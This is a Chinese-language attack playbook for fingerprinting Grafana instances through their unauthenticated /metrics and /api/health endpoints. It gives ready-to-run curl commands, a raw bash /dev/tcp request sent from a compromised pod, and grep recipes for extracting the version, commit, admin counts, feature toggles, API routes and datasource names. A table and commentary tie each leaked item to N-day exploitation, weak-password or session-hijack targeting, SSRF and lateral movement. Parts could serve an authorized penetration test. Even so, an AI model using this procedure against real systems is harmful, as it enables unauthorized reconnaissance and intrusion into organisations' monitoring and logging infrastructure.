# Grafana 未鉴权 /metrics + /api/health：版本指纹 / 部署规模 / 功能开关 / 路由字典 / 已配置数据源实例名清单

## 一、前置条件

1. 目标 Grafana 可达。常见命名 `grafana.<env>.<domain>`、`<brand>25.<domain>`、`monitor.`/`ops.` 前缀；
   也可能是内网 IP 直开 `10.x.x.x:3000`（此时需有可达节点：已控 Pod / 跳板机 / 临时放通的 SG 规则）。
2. 实例未关闭 metrics 端点。Grafana 默认 3000 端口同时提供 `/metrics`、`/api/health`，这两条路由默认不经过登录态校验。
3. 执行机若配了系统代理，必须 `--noproxy '*'`（或 `--resolve` 钉源站 IP）；否则代理错误页 / 截断会让判定失真。
4. 零凭据：不需要任何 Cookie、Authorization、API Key。

## 二、请求与命令

### A. 公网 / 同网段可直接 curl（首选）

```bash
H='<GRAFANA_HOST>:3000'                       # 换成实际主机
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# ① 一发定性：拿精确版本 + commit
curl -sk --noproxy '*' -H "User-Agent: $UA" -i "http://$H/api/health"

# ② 指标端点：0.6–1.1MB 量级，先落盘再本地 grep，不要全量打印
curl -sk --noproxy '*' -H "User-Agent: $UA" -o gm.txt \
     -w 'HTTP=%{http_code} SIZE=%{size_download} CT=%{content_type}\n' "http://$H/metrics"

# ③ 版本 / commit
grep -o 'grafana_build_info{[^}]*}' gm.txt

# ④ 已配置数据源：实例名 + 类型（本条核心）
grep -o 'datasource="[^"]*"' gm.txt | sort | uniq -c | sort -rn
grep -o 'datasource_type="[^"]*"' gm.txt | sort | uniq -c

# ⑤ 部署规模 / 开关 / 路由字典
grep -E '^grafana_(stat_totals|feature_toggles|plugin|http_request|process_)' gm.txt

# ⑥ 阴性对照（必做）：证明只是运维面漏挂鉴权，不是全站开放
for p in /api/frontend/settings /api/search /api/datasources /api/ds/query /api/user; do
  printf '%-26s ' "$p"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "http://$H$p"
done
```

### B. 目标仅内网可达时：从已控 Pod / 跳板机用 bash /dev/tcp 手搓请求

不需要任何工具、不依赖 curl 是否可用，且天然不带 Cookie —— 结论更干净：

```bash
IP='<GRAFANA_INTERNAL_IP>'; PORT=3000
exec 3<>/dev/tcp/$IP/$PORT
printf 'GET /metrics HTTP/1.1\r\nHost: %s:%s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n' "$IP" "$PORT" >&3
cat <&3 > metrics.txt
head -c 400 metrics.txt ; echo
grep -o 'grafana_build_info{[^}]*}' metrics.txt
grep -o 'datasource="[^"]*"' metrics.txt | sort -u
```

注意：内网直连前先确认最小暴露面 —— 若靠临时 SG / 安全组规则放通，测毕立即 Revoke，
不要留长期 `0.0.0.0/0 → tcp/3000`。

## 三、判据

1) `/api/health` → `HTTP/1.1 200`，body：
```json
{"database":"ok","version":"12.4.1","commit":"46a02dc…"}
```

2) `/metrics` → `HTTP 200` + `Content-Type: text/plain; version=0.0.4; charset=utf-8`，首部含：
```
grafana_build_info{branch="release-12.4.1",edition="oss",goversion="go1.25.8",revision="46a02dc…",version="12.4.1"} 1
```
实测体量：12.3.0 约 1,124,573 B / 416 指标族；12.4.1 约 638,061 B（体量随看板/数据源/请求量变化，不看字节数下结论）。

3) 关键泄露族（实测样本）：
```
grafana_stat_totals_admins 1
grafana_stat_totals_viewers 1
grafana_stat_totals_dashboard 5
grafana_stat_totals_data_keys{active="true"} 67
grafana_stat_totals_datasources{plugin_id="prometheus"} 1
grafana_feature_toggles_info{name="sqlExpressions"} 0
grafana_datasource_request_duration_seconds_bucket{code="200",datasource="<biz>logs",datasource_type="loki",method="get",...}
```
（`feature_toggles_info` 每个开关一行；`http_request*` 按路由 + 状态码打标签，等于一份后台路由字典。）

4) 阴性对照：`/api/frontend/settings`、`/api/search`、`/api/datasources`、`/api/ds/query`、`/api/user` 全部
```json
HTTP 401 {"message":"Unauthorized","messageId":"auth.unauthorized","statusCode":401}
```
→ 结论：**运维面差分暴露**，业务面鉴权正常。

## 四、已配置数据源实例名清单（本条核心增量）

`grafana_datasource_request_duration_seconds_*` 等指标的 `datasource` 标签直接是**配置里的数据源实例名**
（不是插件类型），`datasource_type` 是插件类型。两者成对看即可还原「这台 Grafana 接了哪些日志/指标后端、各叫什么」。

实测一例（Grafana 12.4.1，内网）：`datasource` 去重 5 个，命名规律统一为 `<业务>logs`，
`datasource_type` 全部 `loki` → 说明该实例本质是**多租户日志检索前端**，后端是 Loki 网关/集群，
各实例名对应不同业务线的日志租户。这条情报可直接用于：
- 猜 Loki 网关地址与租户命名（`X-Scope-OrgID` 类头），为 SSRF / 内网横向找目标；
- 拿到 admin 后按租户名精确配 datasource，避免瞎试；
- 结合 `plugin_id` 统计判断是否还挂了 prometheus/mysql/postgres。

取数脚本（去重 + 频次，便于看哪个数据源被查得最多＝业务最核心）：
```bash
grep -o 'datasource="[^"]*"' gm.txt | sort | uniq -c | sort -rn
grep -oE 'datasource="[^"]*",datasource_type="[^"]*"' gm.txt | sort -u
```
坑：`datasource` 也可能以 `datasource_uid` 或 `grafana_datasource_*` 前缀出现在其它指标里；
只取 `datasource="..."` 这一种标签形式，别把 `plugin_id`、`status_code` 之类的值混进来。

## 五、泄露项怎么用

| 泄露项 | 直接用途 |
|---|---|
| `version` + `commit` | 精确对齐官方 release / security advisory 做 N-day 差分，不用猜版本；commit 还能定位构建分支 |
| `stat_totals_admins/viewers/dashboard` | 是否单管理员、面板规模（规模小 ⇒ 弱口令/会话劫持性价比高） |
| `stat_totals_data_keys{active="true"}` | 加密数据密钥计数异常大 ⇒ 历史密钥轮换堆积，提示 `grafana.db`/`secret_key` 暴露面 |
| `datasource` + `datasource_type` 标签 | **已配置数据源实例名与类型**：还原内网日志/指标集群命名与租户划分，决定拿到 admin 后横向到哪 |
| `feature_toggles_info{name=...}` | 逐项开关状态，判断危险/实验特性是否开启（如 `sqlExpressions`） |
| `http_request*` | 全量 API 路由 + 状态码直方图，可直接当目录字典用 |

## 六、失败时的常见原因

- **502 / 9 字节 / 代理自签证书页**：走了系统代理。加 `--noproxy '*'`，或 `--resolve $H:443:<源站IP>` 直连。
- **`/metrics` 404 但 `/` 正常**：反代只转发了 `/`，或 Grafana 以 sub_path 部署 → 试 `/grafana/metrics`、`/grafana/api/health`，再试 `:3000` 端口直连。
- **`/metrics` 403 / 被拦**：前面挂了 auth proxy 或 WAF 规则；此时只保留 `/api/health` 一类无关键字路径逐个试。
- **`/api/health` 302 跳登录页**：前置了统一认证（oauth2-proxy 等），换 Host / 换 IP 复测仍如此即可收手。
- **metrics 被关（`metrics.enabled=false`）**：仍可用 `/api/health` 拿 version+commit，够做版本指纹，但拿不到数据源清单。
- **内网直连超时**：是网络层被安全组/NetworkPolicy 拦，不是服务问题；先 confirm 端口可达（`/dev/tcp` 连通即 3 秒内返回），再判断是否有鉴权。

## 七、注意

- 全程零凭据，不要为了取指标去撞登录接口，会触发锁定与审计留痕。
- 指标体量 0.6–1.1MB，只拉一次落盘，本地 grep。
- 判断「是否漏挂鉴权」必须同时有 200 端点与 401 对照端点，单独一个 200 证明不了是配置缺失还是业务本应公开。
- 数据源实例名、内网 IP、Pod 名属于目标侧资产标识，写报告时按需脱敏，但条目里保留「命名规律」这类可复用特征。